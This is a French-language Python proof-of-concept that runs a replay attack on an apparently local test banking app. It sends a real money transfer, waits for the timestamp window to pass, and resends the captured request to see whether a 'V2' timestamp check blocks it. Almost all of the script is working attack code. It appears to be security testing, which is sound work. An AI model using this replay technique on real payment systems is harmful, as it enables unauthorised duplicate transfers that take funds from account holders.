#!/usr/bin/env python3
"""
ATTAQUE REPLAY - VERSION DYNAMIQUE

Utilise les VRAIES données de l'application:
1. Effectue un VRAI transfert depuis l'interface
2. Capture la VRAIE requête envoyée
3. Attend que le timestamp expire
4. Rejouue la MÊME requête capturée

Pas de données mock - tout est dynamique et basé sur des vraies transactions!
"""

import requests
import json
import time
import sys
from datetime import datetime

BASE_URL = "http://127.0.0.1:8000"

# Charger les vraies données depuis le système
def load_real_users():
    """Charger les vrais utilisateurs depuis la base de données JSON"""
    try:
        with open("data/users.json", "r") as f:
            data = json.load(f)
            users = {}
            for user_id, user_info in data.items():
                users[user_id] = {
                    "username": user_info.get("username"),
                    "balance": user_info.get("balance"),
                    "email": user_info.get("email"),
                    "password": "hacker123"  # Mot de passe pour test
                }
            return users
    except:
        print("❌ Impossible de charger les données des utilisateurs")
        return None

def login(username):
    """Se connecter avec les vraies données"""
    resp = requests.post(
        f"{BASE_URL}/login",
        json={"username": username, "password": "hacker123"},
        timeout=5
    )
    if resp.status_code == 200:
        data = resp.json()
        token = data.get("token") or data.get("access_token")
        user_id = data.get("user_id") or data.get("id")
        return token, user_id
    return None, None

def get_user_real_balance(user_id):
    """Récupérer le VRAI solde actuel du serveur"""
    resp = requests.get(f"{BASE_URL}/v1/profile/{user_id}")
    if resp.status_code == 200:
        return resp.json()
    return None

def perform_transfer(from_user_id, to_user_id, amount):
    """
    Effectuer un VRAI transfert et capturer la requête
    Retourne les détails de la requête pour le rejeu
    """
    payload = {
        "to_user_id": int(to_user_id),
        "amount": float(amount),
        "from_user_id": int(from_user_id)
    }
    
    resp = requests.post(
        f"{BASE_URL}/v1/transfer",
        json=payload
    )
    
    return {
        "status_code": resp.status_code,
        "response": resp.json() if resp.status_code == 200 else resp.text,
        "payload": payload,
        "endpoint": f"{BASE_URL}/v1/transfer",
        "method": "POST",
        "headers": {"Content-Type": "application/json"}
    }

def replay_request(captured_request):
    """
    Rejouuer la MÊME requête capturée
    """
    resp = requests.post(
        captured_request["endpoint"],
        json=captured_request["payload"],
        headers=captured_request["headers"]
    )
    
    return {
        "status_code": resp.status_code,
        "response": resp.json() if resp.status_code == 200 else resp.text
    }

def test_replay_dynamic():
    print("\n" + "="*70)
    print("  ATTAQUE REPLAY - VERSION DYNAMIQUE (Données réelles)")
    print("="*70)
    
    # Charger les vrais utilisateurs
    print("\n📂 Chargement des vrais utilisateurs du système...")
    users = load_real_users()
    
    if not users:
        return False
    
    print(f"✅ {len(users)} utilisateurs trouvés")
    
    # Afficher les utilisateurs disponibles
    print("\nUtilisateurs RÉELS du système:\n")
    user_list = sorted(users.keys())
    for uid in user_list:
        user = users[uid]
        print(f"  {uid}. {user['username']:15} | Solde actuel: {user['balance']} FCFA")
    
    # Sélectionner l'attaquant
    print("")
    attacker_id = input("Votre ID (attaquant): ").strip()
    
    if attacker_id not in users:
        print("❌ ID invalide")
        return False
    
    attacker = users[attacker_id]
    
    # Sélectionner le destinataire
    available = [uid for uid in user_list if uid != attacker_id]
    print(f"\nDéstinaires disponibles:")
    for idx, uid in enumerate(available, 1):
        print(f"  {idx}. {users[uid]['username']}")
    
    print("")
    target_choice = input("Numéro du destinataire: ").strip()
    
    try:
        target_id = available[int(target_choice) - 1]
    except:
        print("❌ Choix invalide")
        return False
    
    target = users[target_id]
    amount = 50
    
    print(f"\n{'='*70}")
    print(f"🎯 Configuration du test:")
    print(f"  Attaquant: {attacker['username']} (user {attacker_id})")
    print(f"  Destinataire: {target['username']} (user {target_id})")
    print(f"  Montant: {amount} FCFA")
    print(f"{'='*70}\n")
    
    # Récupérer les soldes RÉELS ACTUELS
    print("1️⃣  Récupération des soldes RÉELS actuels du serveur...\n")
    
    attacker_info_before = get_user_real_balance(attacker_id)
    target_info_before = get_user_real_balance(target_id)
    
    if not attacker_info_before or not target_info_before:
        print("❌ Impossible de récupérer les soldes")
        return False
    
    balance_attacker_before = attacker_info_before["balance"]
    balance_target_before = target_info_before["balance"]
    
    print(f"   Attaquant ({attacker['username']}): {balance_attacker_before} FCFA")
    print(f"   Destinataire ({target['username']}): {balance_target_before} FCFA")
    
    # Effectuer le PREMIER transfert RÉEL
    print(f"\n2️⃣  Effectuer le PREMIER transfert RÉEL...\n")
    
    print(f"   POST {BASE_URL}/v1/transfer")
    print(f"   Payload: {{")
    print(f"     \"from_user_id\": {attacker_id},")
    print(f"     \"to_user_id\": {target_id},")
    print(f"     \"amount\": {amount}")
    print(f"   }}")
    
    captured_request = perform_transfer(attacker_id, target_id, amount)
    
    if captured_request["status_code"] != 200:
        print(f"\n   ❌ Erreur: {captured_request['response']}")
        return False
    
    print(f"\n   ✅ Transfert réussi!")
    print(f"   Réponse: {captured_request['response']}")
    
    # Attendre les vraies réponses du serveur
    print(f"\n3️⃣  Attendre 1 seconde pour que le serveur mette à jour...")
    time.sleep(1)
    
    # Vérifier les soldes après le 1er transfert
    print(f"\n4️⃣  Vérification des soldes après 1er transfert:\n")
    
    attacker_info_1 = get_user_real_balance(attacker_id)
    target_info_1 = get_user_real_balance(target_id)
    
    balance_attacker_1 = attacker_info_1["balance"]
    balance_target_1 = target_info_1["balance"]
    
    print(f"   Attaquant: {balance_attacker_before} → {balance_attacker_1}")
    print(f"   Changement: {balance_attacker_1 - balance_attacker_before} FCFA")
    print()
    print(f"   Destinataire: {balance_target_before} → {balance_target_1}")
    print(f"   Changement: {balance_target_1 - balance_target_before} FCFA")
    
    # Attendre que le timestamp expire
    print(f"\n5️⃣  Attendre 12 secondes (pour que le timestamp expire)...\n")
    
    for i in range(12, 0, -1):
        print(f"   ⏳ {i}s...", end='\r')
        time.sleep(1)
    print("   ✓ Temps écoulé - Prêt pour le rejeu              ")
    
    # Rejouuer la MÊME requête capturée
    print(f"\n6️⃣  Rejouuer la MÊME requête capturée...\n")
    
    print(f"   POST {BASE_URL}/v1/transfer")
    print(f"   Payload (IDENTIQUE): {{")
    print(f"     \"from_user_id\": {attacker_id},")
    print(f"     \"to_user_id\": {target_id},")
    print(f"     \"amount\": {amount}")
    print(f"   }}")
    
    replay_result = replay_request(captured_request)
    
    if replay_result["status_code"] != 200:
        print(f"\n   ❌ Le rejeu a échoué ({replay_result['status_code']})")
        print(f"   Réponse: {replay_result['response']}")
        print(f"\n{'='*70}")
        print(f"✅ PROTECTION FONCTIONNELLE")
        print(f"   V2 a bloqué la requête rejouée")
        print(f"{'='*70}\n")
        return False
    
    print(f"\n   ✅ Rejeu accepté!")
    print(f"   Réponse: {replay_result['response']}")
    
    # Attendre la mise à jour du serveur
    print(f"\n7️⃣  Attendre 1 seconde pour la mise à jour du serveur...")
    time.sleep(1)
    
    # Vérifier les soldes après le rejeu
    print(f"\n8️⃣  Vérification des soldes après REJEU:\n")
    
    attacker_info_2 = get_user_real_balance(attacker_id)
    target_info_2 = get_user_real_balance(target_id)
    
    balance_attacker_2 = attacker_info_2["balance"]
    balance_target_2 = target_info_2["balance"]
    
    print(f"   Attaquant: {balance_attacker_1} → {balance_attacker_2}")
    print(f"   Changement après rejeu: {balance_attacker_2 - balance_attacker_1} FCFA")
    print()
    print(f"   Destinataire: {balance_target_1} → {balance_target_2}")
    print(f"   Changement après rejeu: {balance_target_2 - balance_target_1} FCFA")
    
    # Résultat final
    print(f"\n{'='*70}")
    print(f"RÉSULTAT FINAL:")
    print(f"{'='*70}\n")
    
    print(f"💰 BILAN COMPLET:\n")
    print(f"Attaquant ({attacker['username']}):")
    print(f"  Avant:           {balance_attacker_before} FCFA")
    print(f"  Après 1er:       {balance_attacker_1} FCFA (−{amount})")
    print(f"  Après rejeu:     {balance_attacker_2} FCFA (−{amount} supplémentaires!)")
    print(f"  Total perdu:     {balance_attacker_before - balance_attacker_2} FCFA\n")
    
    print(f"Destinataire ({target['username']}):")
    print(f"  Avant:           {balance_target_before} FCFA")
    print(f"  Après 1er:       {balance_target_1} FCFA (+{amount})")
    print(f"  Après rejeu:     {balance_target_2} FCFA (+{amount} supplémentaires!)")
    print(f"  Total reçu:      {balance_target_2 - balance_target_before} FCFA\n")
    
    if balance_target_2 > balance_target_1:
        print(f"{'='*70}")
        print(f"🚨 VULNÉRABILITÉ CONFIRMÉE!")
        print(f"{'='*70}\n")
        print(f"✗ La MÊME requête a été acceptée DEUX FOIS!")
        print(f"✗ Le destinataire a reçu {amount * 2} FCFA au total")
        print(f"✗ L'attaquant a envoyé {amount * 2} FCFA au total")
        print(f"✗ Une requête capturée peut être rejouée indéfiniment!\n")
        print(f"💡 Cet exemple utilise des VRAIES données de l'application!")
        print(f"{'='*70}\n")
        return True
    else:
        print(f"{'='*70}")
        print(f"✅ PROTECTION FONCTIONNELLE")
        print(f"{'='*70}\n")
        print(f"✓ Le rejeu a été bloqué")
        print(f"✓ V2 valide le timestamp (>10s = rejet)")
        print(f"{'='*70}\n")
        return False

if __name__ == "__main__":
    try:
        success = test_replay_dynamic()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n\n👋 Interruption détectée")
        sys.exit(1)
